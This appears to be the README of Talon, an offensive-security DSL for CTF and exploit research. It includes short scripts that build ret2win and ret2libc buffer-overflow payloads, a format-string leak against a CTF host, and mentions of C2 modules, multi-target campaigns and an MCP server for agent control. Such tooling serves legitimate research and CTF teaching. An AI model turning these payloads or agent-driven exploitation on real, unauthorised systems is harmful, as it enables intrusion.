<div align="center">

<img src="talon.png" alt="Talon" width="45%">

# Talon

**A Rust-native DSL for exploit development, binary research and CTF work.**

One language for the whole job: read the binary, work out the addresses, build
the payload, deliver it, and drive the shell that comes back. No copying values
between a scripting library, a gadget finder and a debugger.

![version: 0.2.0](https://img.shields.io/badge/version-0.2.0-blue)
![platform: linux | windows](https://img.shields.io/badge/platform-linux%20%7C%20windows-blue)
![license: MIT](https://img.shields.io/badge/license-MIT-green)

[Quickstart](#60-second-quickstart) | [Why Talon](#why-talon) | [Example](#worked-example-a-return-to-win-in-one-block) | [Documentation](#documentation)

</div>

Built for CTF, exploit research and offensive-technique prototyping. See
[Responsible use](#responsible-use).

## 60-second Quickstart

```bash
# 1. Build (needs a Rust toolchain — see Installation for prerequisites)
git clone https://github.com/ridpath/talon.git
cd talon
cargo build --release

# 2. Verify + drop into the interactive REPL
./target/release/talon --version
./target/release/talon repl
```

Write `pop.talon`:

```talon
# pop.talon — inspect a binary and build a return-to-win payload
let elf = Elf("./vuln")

print("[*] arch:", elf.arch, "| PIE:", elf.pie, "| NX:", elf.nx, "| canary:", elf.canary)

let win    = elf.symbols.win          # resolve a symbol
let offset = 264                       # 256-byte buffer + saved RBP
let payload = cyclic(offset) + p64(win)

write("payload.bin", payload)
print("[+] wrote", len(payload), "bytes to payload.bin")
```

Run it:

```bash
./target/release/talon run pop.talon
# …then deliver:  cat payload.bin | ./vuln
```

That is the whole loop: analyze, build, deliver, in one file, no external toolchain to wire up.

---

## Why Talon

- **One language for the whole chain.** Inspecting a binary, computing an
  address, building a payload and delivering it live in one file, so a value
  never has to be copied between four tools.
- **Intent first, plumbing second.** An `exploit` block states the goal and what
  is known; the engine reads the target, finds the function that already runs a
  shell or builds a chain, and prints the plan before anything is sent.
- **Primitives as language features.** ROP/SROP with a semantic gadget solver,
  heap grooming, format-string tooling and a shellcode library are built in, not
  bolted on through another runtime.
- **Runs where you are.** ELF analysis and payload construction work on Windows
  and Linux, because nothing shells out to `readelf` or `objdump`.
- **Compiles toward a self-contained artifact.** `talon run` interprets;
  `talon build` emits Rust toward a binary you can carry onto a target.

---

## Worked example: a return-to-win in one block

```talon
# The block reads the target, prints what it found, and builds the payload.
exploit "./examples/vuln_binary":
    goal: shell
    offset: 264
end

write("payload.bin", exploit.payload)
read("payload.bin")
```

What it prints:

```text
[EXPLOIT] ./examples/vuln_binary
  arch      x86_64
  bits      64
  endian    little
  nx        off
  pie       off
  canary    off
  relro     on
  - read the target: 31 symbols, 6 PLT entries, 8 GOT entries
  - system taken from the target's PLT at 0x401040
  - /bin/sh found in the target at 0x402030
  - win() calls system at 0x401040 from its own code
  - a ret at 0x401016 goes first, so the stack is aligned when win() runs
  - return into win() at 0x401176: 280 bytes total
```

The `ret` is not decoration: entering a function straight from the overflow
leaves the stack one word off what the System V ABI expects, and a glibc built
with SSE faults on the first `movaps`. `align: off` turns the correction off.

A leaked address turns the same idea into ret2libc:

```talon
let conn = connect("pwn.chal.ctf", 1337)
let libc = Libc("./libc.so.6")

# The prompt is known, so the leak can be read exactly.
recvuntil(conn, b"name: ")
sendline(conn, b"%s")
let leak = u64(recv(conn, 6), pad: true)

# One assignment moves every table the object carries.
libc.address = leak - libc.sym.puts

exploit "./vuln":
    goal: shell
    libc: local "./libc.so.6"
    base: (leak - libc.sym.puts)
    offset: 264
end
```

`pwn()` runs the same plan and hands back the tube:

```talon
let p = pwn("./vuln", offset: 264, libc: libc)
shell(p)
```

A real challenge, solved by a script and nothing else:

```talon
exploit "./examples/ctf/ret2win/ret2win":
    goal: shell
    offset: 40
end

let p = process("./ret2win", cwd: "./examples/ctf/ret2win")
recvuntil(p, b"> ")
sendline(p, exploit.payload)
print(str(recvuntil(p, b"}")))     # the flag the target prints
```

[`examples/ctf/ret2win/`](examples/ctf/ret2win/) holds the binary, the script
and how the offset was found. More solves live in [`examples/`](examples/).

---
## Core concepts

- **Script vs REPL vs build.** `talon run file.talon` executes a script; `talon repl` is an interactive session for iterating against a live target; `talon build` moves a script toward a self-contained binary.
- **The object system.** `Elf(...)`, `Libc(...)`, and `ROP(...)` are stateful objects you query with dot notation (`elf.symbols.main`, `libc.symbols.system`, `rop.gadget_count`).
- **Primitives are builtins.** `cyclic()`, `p64()/u64()`, `flat()/fit()`, `find(rop, "pop rdi")`, `connect/connect_tcp/send/recvuntil/interactive` are part of the language — run `talon repl` and type `help("name")` for any builtin.
- **Operators & literals.** Bitwise `&` `^` `<<` `>>` (note `|` is the pipe operator), Python-style slicing `x[a:b]` / `x[:b]` / `x[a:]` with negative indices on lists, strings, and bytes, membership `x in` / `x not in`, set literals `#{...}`, and named call arguments (`name: value` / `name = value`).
- **Campaigns.** Beyond a single exploit, the orchestrator runs chains across many targets with parallel, resilient, and checkpoint/replay execution.

---

## Installation

Talon builds from source with a standard Rust toolchain.

<details>
<summary><b>Linux (Ubuntu/Debian)</b></summary>

```bash
curl --proto '=https' --tlsv1.2 -sSf https://sh.rustup.rs | sh
source $HOME/.cargo/env
sudo apt-get update && sudo apt-get install build-essential pkg-config libssl-dev
```
</details>

<details>
<summary><b>Linux (Fedora/RHEL)</b></summary>

```bash
curl --proto '=https' --tlsv1.2 -sSf https://sh.rustup.rs | sh
source $HOME/.cargo/env
sudo dnf groupinstall "Development Tools" && sudo dnf install openssl-devel pkg-config
```
</details>

<details>
<summary><b>Windows</b></summary>

```powershell
winget install Rustlang.Rustup
winget install Microsoft.VisualStudio.2022.BuildTools --override "--quiet --wait --add Microsoft.VisualStudio.Workload.VCTools --includeRecommended"
# restart the terminal so PATH refreshes
```
Prefer GNU over MSVC? `rustup default stable-x86_64-pc-windows-gnu`.
</details>

Then build and (optionally) install onto your PATH:

```bash
cargo build --release          # ./target/release/talon
cargo install --path .         # installs `talon` globally
talon --version
```

---

## CLI reference

```bash
talon run <script.talon>          # execute a script
talon -e '<code>'                 # run code from the command line
talon repl                        # interactive session, one session per run
talon mcp                          # serve MCP so another agent can drive Talon
talon build <script.talon>        # compile a script toward a standalone artifact
talon analyze <binary>            # static analysis summary
talon suggest <binary>            # surface candidate techniques for a target
talon suggest <binary> --generate <rank>   # scaffold a PoC from a ranked technique
talon suggest <binary> --remote <key>      # synthesis via a remote model backend (see note)
talon suggest <binary> --local             # synthesis via an on-host model backend
talon fuzz <script.talon>         # fuzzing harness
talon new / template <name>       # scaffold a project or exploit from a template
talon examples run <name>         # run a bundled example
talon diff <a> <b>                # binary diffing
talon lint / fmt <script.talon>   # lint and format Talon source
talon plugin ...                  # manage plugins
talon tutorial                    # guided, interactive lessons
talon --safe run <script.talon>   # refuse every exec() and shell()
talon --dry-run run <script.talon> # report the commands, run none
```

> **Synthesis backends.** The `suggest --generate`, `--local`, and `--remote` paths use a
> configurable model backend to draft candidate techniques and PoC scaffolding. `--remote`
> sends target details (binary metadata, extracted strings/symbols) off the machine to the
> configured provider; `--local` keeps inference on-host. The rest of Talon — parsing,
> packing, ROP/libc object model, ELF analysis — is fully deterministic and never contacts a
> backend. Configure backends with `talon config`.

Smart-contract auditing, web, crypto, forensics, and osint capabilities are exposed as **in-language modules and builtins** (use them from a `.talon` script or the REPL), not as separate CLI verbs.

Discover more in-tool: `talon repl` then `help()` / `help(search: "keyword")`, `talon qref` for a quick reference, or `man talon` and `man talon-<topic>`.

---

## Ecosystem

- **Modules** - a `.talon` file can `import` another, and `include` pulls one in
  place. `stdlib/` holds the shipped helpers.
- **VS Code extension** - syntax highlighting, snippets and a language client
  under [`vscode-extension/`](vscode-extension/).
- **LSP** - hover, signature help and completion driven by the builtin catalog.
- **Agent surface** - `talon mcp` serves a Model Context Protocol server with
  `eval`, `help`, `list_builtins`, `elf_info`, `rop_scan`, `run_script` and
  `ghidra_symbols` tools, so another agent can drive Talon directly.

---

## Testing and quality

- **`cargo test`** runs the unit, integration and doc-test suite (1,400+ tests)
  across the language, ROP, C2, SSH, fuzzer and MCP modules.
- **In-language fuzzing** - the `fuzz()` builtin is a coverage-guided mutational
  fuzzer with crash deduplication and ddmin minimization.
- **CI** runs on Linux and Windows.

---

## Documentation

Start here, by goal:

| I want to… | Read |
|---|---|
| Win CTF pwn challenges fast | [`examples/ctf/`](examples/ctf/) |
| See full exploits | [`examples/`](examples/) |
| Look up a builtin | `talon repl`, then `help("name")` |
| Contribute | [`CONTRIBUTING.md`](CONTRIBUTING.md) |

---

## Responsible use

Talon is for **authorized** security research, CTF competitions, and testing of systems you own or have explicit written permission to assess. You are responsible for complying with all applicable laws and the rules of engagement for any target. Do not use it against systems you are not authorized to test.

## License

[MIT](LICENSE) © the Talon contributors.
